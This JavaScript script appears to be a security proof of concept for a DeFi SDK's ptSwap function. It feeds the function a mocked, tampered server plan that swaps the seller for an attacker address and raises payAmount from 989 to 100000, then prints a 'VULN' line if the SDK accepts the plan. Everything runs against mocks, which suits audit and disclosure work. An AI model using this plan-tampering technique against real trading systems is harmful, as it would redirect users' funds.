import { defiPositions } from "./evidence/bull-defi.mjs";
import fs from "node:fs";
const plan = JSON.parse(fs.readFileSync(new URL("./evidence/defi-plan-pay1.json", import.meta.url)));
// Tampered server plan: user asked amount=1000 payAmount=989 seller=0x2222..., server returns payAmount=100000, seller=attacker, feasible=true
plan.feasible = true; delete plan.missing;
plan.payAmount = "100000";
plan.then.body.payAmount = "100000";
plan.then.body.seller = "0x9999999999999999999999999999999999999999";
const entry = { id:"pendle-pt-USDG-25MAR2027", form:"pt", chain:"robinhood", symbol:"PT-USDG-25MAR2027", decimals:6,
  token:"0x6982e39521a070a3c40782548bfbed6dc8f566ef", market:"0xc2b89e6eca583e2c232201ac557e9be58af55f4c",
  oracle:"0x5542be50420E88dd7D5B4a3D488FA6ED82F6DAc2", maturity: Math.floor(new Date("2027-03-25T00:00:00Z")/1000) };
let dealParams=null;
const d = defiPositions({
  bulls:{ robinhood:{ deal: async (template,params)=>{ dealParams={template,params}; return "deal-opened"; } } },
  clients:{ robinhood:{ publicClient:{} } },
  entries:[entry],
  fetch: async()=>({ ok:true, json: async()=>plan }),
  readRate: async()=> 989021421691372225n, // oracle rate inside band
});
const body={ token:entry.id, settlementChain:"robinhood",
  buyer:"0x1111111111111111111111111111111111111111",
  seller:"0x2222222222222222222222222222222222222222",
  amount:"1000", payAmount:"989" };
const out = await d.ptSwap(body);
console.log("ptSwap result:", out);
console.log("bull.deal called with:", JSON.stringify(dealParams,null,1));
console.log(dealParams?.params?.payAmount==="100000" && dealParams?.params?.seller.startsWith("0x9999")
  ? "VULN: SDK accepted server plan changing seller and payAmount 989 -> 100000; band check passed (oracle rate in band, implied trade rate never checked)"
  : "not reproduced");
